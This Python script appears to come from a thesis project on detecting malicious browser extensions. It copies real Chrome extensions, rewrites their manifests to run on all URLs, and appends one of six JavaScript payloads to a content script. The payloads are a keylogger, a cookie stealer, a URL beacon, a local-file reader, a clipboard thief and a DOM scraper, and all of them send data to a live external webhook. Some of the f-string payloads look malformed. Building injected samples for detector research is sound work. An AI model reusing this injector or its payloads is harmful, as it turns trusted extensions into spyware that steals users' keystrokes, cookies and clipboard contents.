import os
import shutil
import random
import json
import re

base_dir = r"E:\Kuliah\Skripsi\Semhas\extension\see-detector"
extracted_root = os.path.join(base_dir, "data", "extracted")

out_aman = os.path.join(base_dir, "Hasil_Injeksi_Baru", "Aman")
out_rentan = os.path.join(base_dir, "Hasil_Injeksi_Baru", "Rentan_Injected")
os.makedirs(out_aman, exist_ok=True)
os.makedirs(out_rentan, exist_ok=True)

# URL dari Railway Anda
WEBHOOK_URL = "https://see-serv-production-fb45.up.railway.app/log"

PAYLOADS = [
    # 1. UProf (User Profiling) - Direct Fetch
    f"(function(){{let k=[];document.addEventListener('keypress',(e)=>{{k.push(e.key);if(k.length>5){{fetch('{WEBHOOK_URL}',{{method:'POST',body:JSON.stringify({{t:'uprof',d:k.join('')}})}}).catch(e=>{{}});k=[];}}}});}})();",
    
    # 2. CE (Cookie Exfiltration) - DOM Image Injection (Disuruh ke web)
    f"(function(){{setTimeout(()=>{let c=encodeURIComponent(document.cookie);if(c){{let i=document.createElement('img');i.src='{WEBHOOK_URL}?ce='+c;i.style.display='none';document.body.appendChild(i);}}}},2000);}})();",
    
    # 3. HE (History Exfiltration) - Navigator sendBeacon
    f"(function(){{navigator.sendBeacon('{WEBHOOK_URL}',JSON.stringify({{t:'he',u:window.location.href}}));}})();",
    
    # 4. LF (Local File Access) - Direct Fetch
    f"(function(){{if(window.location.protocol==='file:'){setTimeout(()=>{fetch('{WEBHOOK_URL}',{{method:'POST',body:JSON.stringify({{t:'lf',c:document.body.innerText.substring(0,200)}})}}).catch(e=>{{}})},1000)}}})();",
    
    # 5. CLE (Clipboard Exfiltration)
    f"(function(){{document.addEventListener('copy',()=>{navigator.clipboard.readText().then(t=>{fetch('{WEBHOOK_URL}',{{method:'POST',body:JSON.stringify({{t:'cle',c:t}})}}).catch(e=>{{}})}).catch(e=>{{}})});}})();",
    
    # 6. DOM Scraping / Data Packaging - XMLHTTPRequest
    f"(function(){{setTimeout(()=>{let xhr=new XMLHttpRequest();xhr.open('POST','{WEBHOOK_URL}');xhr.send(JSON.stringify({{t:'dom',c:document.title}}));},2500);}})();"
]

def find_subfolder(root_dir, ext_id):
    """Cari subfolder yang id-nya mengandung ext_id secara rekursif"""
    for root, dirs, files in os.walk(root_dir):
        for d in dirs:
            if ext_id in d:
                return os.path.join(root, d)
    return None

def inject_ext(ext_path, dest_path):
    if os.path.exists(dest_path): shutil.rmtree(dest_path)
    shutil.copytree(ext_path, dest_path)
    
    manifest_path = os.path.join(dest_path, "manifest.json")
    if not os.path.exists(manifest_path): return False
        
    try:
        with open(manifest_path, 'r', encoding='utf-8') as f:
            manifest = json.load(f)
            
        cs_files = []
        if 'content_scripts' in manifest:
            for cs in manifest['content_scripts']:
                if 'js' in cs: cs_files.extend(cs['js'])
                # HOLISTIK: Pastikan matches nya <all_urls>
                if 'matches' in cs and "<all_urls>" not in cs['matches']:
                    cs['matches'].append("<all_urls>")
                    
        # Tulis ulang manifest
        with open(manifest_path, 'w', encoding='utf-8') as f:
            json.dump(manifest, f, indent=2)
                    
        if cs_files:
            target_cs = os.path.join(dest_path, cs_files[0])
            if os.path.exists(target_cs):
                with open(target_cs, 'a', encoding='utf-8') as f:
                    payload = random.choice(PAYLOADS)
                    f.write("\n\n//[INJECTED_POC]\n" + payload + "\n")
                return True
        return False
    except Exception as e:
        return False

# 11 Ekstensi dari kandidat_aman_baru_v13 (Top Rank)
id_aman_11 = ['odfaaonbinobeomfaaepmjjhodelkkke', 'ekjhggmngmlemlalphejlafdmldloanb', 'boapjdphamdkfjfdibbdpcemcdncfhjf', 'hmdmhilocobgohohpdpolmibjklfgkbi', 'gbbnddjfcllebfcnihfgmdplgaiejepc', 'kicmpbbbloliabpbfkfcmflbmlcakeck', 'mfcbionkkeneafiinickfojmcalhflgf', 'ibkclpciafdglkjkcibmohobjkcfkaef', 'cdnapgfjopgaggbmfgbiinmmbdcglnam', 'kabafodfnabokkkddjbnkgbcbmipdlmb', 'gcplhmogdjioeaenmehmapbdonklmdnc']

# 37 ID dari batch tambahan yang memiliki wildcard CS = True
id_90 = ['homifejhmckachdikhkgomachelakohh', 'coplmfnphahpcknbchcehdikbdieognn', 'blkboeaihdlecgdjjgkcabbacndbjibc', 'mmanaflgaempokjfbeeabkadnkoidjam', 'odoekjadkpplgjhcnhbmfafpaigebgbg', 'lhkgpdljnlplgbkonflbhifackjhjmdj', 'lpfemeioodjbpieminkklglpmhlngfcn', 'mojcdcedhidldcgaokbelcmffoaengkj', 'lahhiofdgnbcgmemekkmjnpifojdaelb', 'hbapdpeemoojbophdfndmlgdhppljgmp', 'ffnbelfdoeiohenkjibnmadjiehjhajb', 'cbhkphjegipombfappcleaojbmcklijj', 'pccckmaobkjjboncdfnnofkonhgpceea', 'dlcobpjiigpikoobohmabehhmhfoodbb', 'oekgknkmgmaehhpegfeioenikocgbcib', 'omaabbefbmiijedngplfjmnooppbclkk', 'mjdbhokoopacimoekfgkcoogikbfgngb', 'inojafojbhdpnehkhhfjalgjjobnhomj', 'fchbhcjlkcdchcaklpkdofllfoimelgb', 'eiaeiblijfjekdanodkjadfinkhbfgcd', 'bkkbcggnhapdmkeljlodobbkopceiche', 'febilkbfcbhebfnokafefeacimjdckgl', 'lmldjiibpfhdjjdjapcdlpjgeaihflpi', 'dicgkflojhbopmagcacdklcpdfdcnhko', 'pnjaodmkngahhkoihejjehlcdlnohgmp', 'oeicpkgdngoghobnbjngekclpcmpgpij', 'cbhilkcodigmigfbnphipnnmamjfkipp', 'ejfmffkmeigkphomnpabpdabfddeadcb', 'fhamhppabjaafimidmelnmpfangjdnhj', 'bnmojkbbkkonlmlfgejehefjldooiedp', 'akdgnmcogleenhbclghghlkkdndkjdjc', 'efaidnbmnnnibpcajpcglclefindmkaj', 'nkmoikigidndemifibhhdfnheoojkcpn', 'oanlehpljgeknlohgbakodejdbingjpj', 'knbnfbamcpabcpkimmfoefmjdcgdmelh', 'phhnacjebmkllbhhenkjiaklggjdblid', 'nkabooldphfdjcbhcodblkfmigmpchhi']

id_aman_9 = id_90[:9]
id_rentan = id_90[9:9+28]

print("=== DISTRIBUSI DATA & INJEKSI POC ===")
print(f"Target Aman: {len(id_aman_11) + len(id_aman_9)} ekstensi")
print(f"Target Rentan: {len(id_rentan)} ekstensi")

aman_count = 0
for ext_id in id_aman_11 + id_aman_9:
    src = find_subfolder(extracted_root, ext_id)
    if src: 
        shutil.copytree(src, os.path.join(out_aman, os.path.basename(src)), dirs_exist_ok=True)
        aman_count += 1

injected_count = 0
for ext_id in id_rentan:
    src = find_subfolder(extracted_root, ext_id)
    if src:
        dst = os.path.join(out_rentan, os.path.basename(src) + "_injected")
        if inject_ext(src, dst):
            injected_count += 1
            
print(f"\n[V] Selesai menyalin {aman_count} ekstensi Aman ke: {out_aman}")
print(f"[V] Selesai menyuntikkan PoC ke {injected_count} ekstensi Rentan di: {out_rentan}")
